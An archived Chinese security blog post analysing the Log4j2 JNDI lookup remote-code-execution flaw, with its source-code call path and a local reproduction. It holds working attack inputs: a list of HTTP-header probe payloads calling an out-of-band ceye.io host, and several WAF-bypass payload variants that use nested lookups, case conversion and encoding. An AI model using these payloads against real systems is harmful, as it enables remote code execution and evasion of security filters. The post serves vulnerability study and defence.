---
title: Log4j2远程代码执行
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/07/22/Log4j2%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C
published_at: '2025-07-22'
archived_at: '2027-01-02'
category: 04-vuln-research
tags:
- Log4j
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:6c6d31bac968d80502663d80d9372a18fa71c92963c4745448b28615dffd2626
---

> **原文标题**：Log4j2远程代码执行
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/07/22/Log4j2%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C>
> **发布日期**：2025-07-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.07.22

更新2025.07.22

阅读**约 3 分钟**

标签**1**

## 前言

Log4j感觉还是比较好利用的，在shagou大佬的面试中，给出一个log4j漏洞绕过payload，要求分析研判，虽说能一眼看出时log4j的利用，但是也是头一次见了。

## 环境配置

- JDK8u65
- Log4j 2.14.1
- CC3.2.1

在8u191后，Log4j还是可以利用的，但是要用高版本的绕过手段

依赖导入如下：

```xml
<dependency>
  <groupId>org.apache.logging.log4j</groupId>
  <artifactId>log4j-core</artifactId>
  <version>2.14.1</version>
</dependency>

<dependency>
  <groupId>commons-collections</groupId>
  <artifactId>commons-collections</artifactId>
  <version>3.2.1</version>
</dependency>
```

## 漏洞详情

### 漏洞成因

原因是Log4j提供了Lookups的能力(关于Lookups可以点这里去看官方文档的介绍)，简单来说就是变量替换的能力。

在Log4j将要输出的日志拼接成字符串之后，它会去判断字符串中是否包含`${`和`}`,如果包含了，就会当作变量交给`org.apache.logging.log4j.core.lookup.StrSubstitutor`这个类去处理，根据前缀调用不同的解析器，其中JNDI解析器就为本次漏洞源头。

### 探测payload

```java
X-Client-IP: ${jndi:ldap://1644763261510dpicz.zdl7qs.ceye.io/VXBQo}
X-Remote-IP: ${jndi:ldap://1644763261510jnabe.zdl7qs.ceye.io/vl}
X-Remote-Addr: ${jndi:ldap://1644763261510xplnj.zdl7qs.ceye.io/hTE}
X-Forwarded-For: ${jndi:ldap://1644763261510lbnhl.zdl7qs.ceye.io/hvgsw}
X-Originating-IP: ${jndi:ldap://1644763261510pbhdy.zdl7qs.ceye.io/LxrC}
True-Client-IP: ${jndi:rmi://1644763261510jjchm.zdl7qs.ceye.io/FrfXm}
Originating-IP: ${jndi:rmi://1644763261510jctho.zdl7qs.ceye.io/vbP}
X-Real-IP: ${jndi:rmi://1644763261510fyvxt.zdl7qs.ceye.io/fWmjt}
Client-IP: ${jndi:rmi://1644763261510nfaoa.zdl7qs.ceye.io/mS}
X-Api-Version: ${jndi:rmi://1644763261510daeem.zdl7qs.ceye.io/IdJ}
Sec-Ch-Ua: ${jndi:dns://1644763261510wjiit.zdl7qs.ceye.io/IX}
Sec-Ch-Ua-Platform: ${jndi:dns://1644763261510dacbb.zdl7qs.ceye.io/ftA}
Sec-Fetch-Site: ${jndi:dns://1644763261510rypwe.zdl7qs.ceye.io/asWuD}
Sec-Fetch-Mode: ${jndi:dns://1644763261510osrig.zdl7qs.ceye.io/zc}
Sec-Fetch-User: ${jndi:dns://1644763261510uvfsl.zdl7qs.ceye.io/oNpOs}
Sec-Fetch-Dest: ${jndi:dns://1644763261510ptqen.zdl7qs.ceye.io/fGwFl}
```

### 影响版本

- 2.x <= log4j <= 2.15.0-rc1

## 漏洞复现与分析

### 漏洞复现

首先使用yakit工具（可以自己起RMI服务，我这里直接使用工具）生成一个jndi反连地址

![Log4j2远程代码执行](./images/01.webp)

执行以下代码，生成该类的logger类，调用logger的error方法，payload放入，即可实现JNDI

```java
public class log4jTest {

    private static final Logger LOGGER = LogManager.getLogger(log4jTest.class);

    public static void main(String[] args) {
        String s = "${jndi:ldap://127.0.0.1:8085/RQqSMKMk}";
        LOGGER.error("{}",s);
    }
}
```

成功弹出计算器

![Log4j2远程代码执行](./images/02.webp)

### 漏洞分析

我们看`logger.error()`（这里error可以换成其他方法，例如info）方法，会调用到`loggerConfig#processLogEvent`

```java
private void processLogEvent(final LogEvent event, final LoggerConfigPredicate predicate) {
    event.setIncludeLocation(isIncludeLocation());
    if (predicate.allow(this)) {
        callAppenders(event);
    }
    logParent(event, predicate);
}
```

之后`AbstractOutputStreamAppender#tryAppend`会encode对应事件，将`${param}`中的param解析出来

```java
private void tryAppend(final LogEvent event) {
    if (Constants.ENABLE_DIRECT_ENCODERS) {
        directEncodeEvent(event);
    } else {
        writeByteArrayToManager(event);
    }
}

protected void directEncodeEvent(final LogEvent event) {
    getLayout().encode(event, manager);
    if (this.immediateFlush || event.isEndOfBatch()) {
        manager.flush();
    }
}
```

最后调用到`StrSubstitutor#resolveVariable`，将对应参数解析出结果

```java
protected String resolveVariable(final LogEvent event, final String variableName, final StringBuilder buf,
                                    final int startPos, final int endPos) {
    final StrLookup resolver = getVariableResolver();
    if (resolver == null) {
        return null;
    }
    return resolver.lookup(event, variableName);
}
```

该`resolver`会根据前缀的不同，调用不同类的lookup方法

![Log4j2远程代码执行](./images/03.webp)

当jndi为前缀时，会调用`Interpolator#lookup`，其中`value = event == null ? lookup.lookup(name) : lookup.lookup(event, name);`这行代码会调用JndiLookup的lookup方法，从而造成JNDI注入

```java
public String lookup(final LogEvent event, String var) {
        if (var == null) {
            return null;
        }

        final int prefixPos = var.indexOf(PREFIX_SEPARATOR);
        if (prefixPos >= 0) {
            final String prefix = var.substring(0, prefixPos).toLowerCase(Locale.US);
            final String name = var.substring(prefixPos + 1);
            final StrLookup lookup = strLookupMap.get(prefix);
            if (lookup instanceof ConfigurationAware) {
                ((ConfigurationAware) lookup).setConfiguration(configuration);
            }
            String value = null;
            if (lookup != null) {
                value = event == null ? lookup.lookup(name) : lookup.lookup(event, name);
            }

            if (value != null) {
                return value;
            }
            var = var.substring(prefixPos + 1);
        }
        if (defaultLookup != null) {
            return event == null ? defaultLookup.lookup(var) : defaultLookup.lookup(event, var);
        }
        return null;
    }
```

## WAF绕过

在很多WAF的检测中，是基于关键字`jndi:`等关键词的判断进行拦截的

### 解析特性

log4j在解析时会有以下特性，可以很好的帮我们绕过WAF

- 如果在参数未定义的情况下,`:-`后面的值就是默认值

![Log4j2远程代码执行](./images/04.webp)

- 引用环境变量，例如`${env:PATH}`
- 通过`upper`和`lower`进行大小写变换

### 绕过方式

#### 利用${}默认值绕过

例如以下这个payload，并不会检测到关键字`jndi:`，首先会解析`${::-J}`，这部分会被解析为`J`，与后面拼接为`${Jndi:ldap://127.0.0.1:1389/Calc}`，从而绕过WAF

```
${${::-J}ndi:ldap://127.0.0.1:1389/Calc}
```

#### 通过lower和upper绕过

之前看源码可以知道，`${}`中支持解析的头部有`date, java, marker, ctx, lower, upper, jndi, main, jvmrunargs, sys, env, log4j`，其中有`lower`和`upper`

通过lower和upper绕过其实和利用默认值绕过是一样的

```
logg.info("${${lower:J}ndi:ldap://127.0.0.1:1389/Calc}");
logg.info("${${upper:j}ndi:ldap://127.0.0.1:1389/Calc}");
....
```

除此之外，可以使用特殊字符的大小写转化进行绕过（之前打CTF的中就有这种利用方式）

```
ı => upper => i (Java 中测试可行)
ſ => upper => S (Java 中测试可行)
İ => upper => i (Java 中测试不可行)
K => upper => k (Java 中测试不可行)
```

因此可以使用特殊字符，经过大小写变换后，绕过WAF

```
logg.error("${jnd${upper:ı}:ldap://127.0.0.1:1389/Calc}");
...
```

#### 编码绕过

这个漏洞的触发点可能在任何部分，在有些传输的地方，后端可能会有一些`unicode`和`hex`解码的特性，因此可以通过编码绕过

```
{"key":"\u0024\u007b"}
{"key":"\x24\u007b"}
```

[# Log4j](/tags/Log4j/)

[更新一篇
**XStream反序列化**](/2025/07/23/XStream%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)
[更早一篇
**CVE-2025-24813**](/2025/07/22/CVE-2025-24813RCE%E5%A4%8D%E7%8E%B0/)
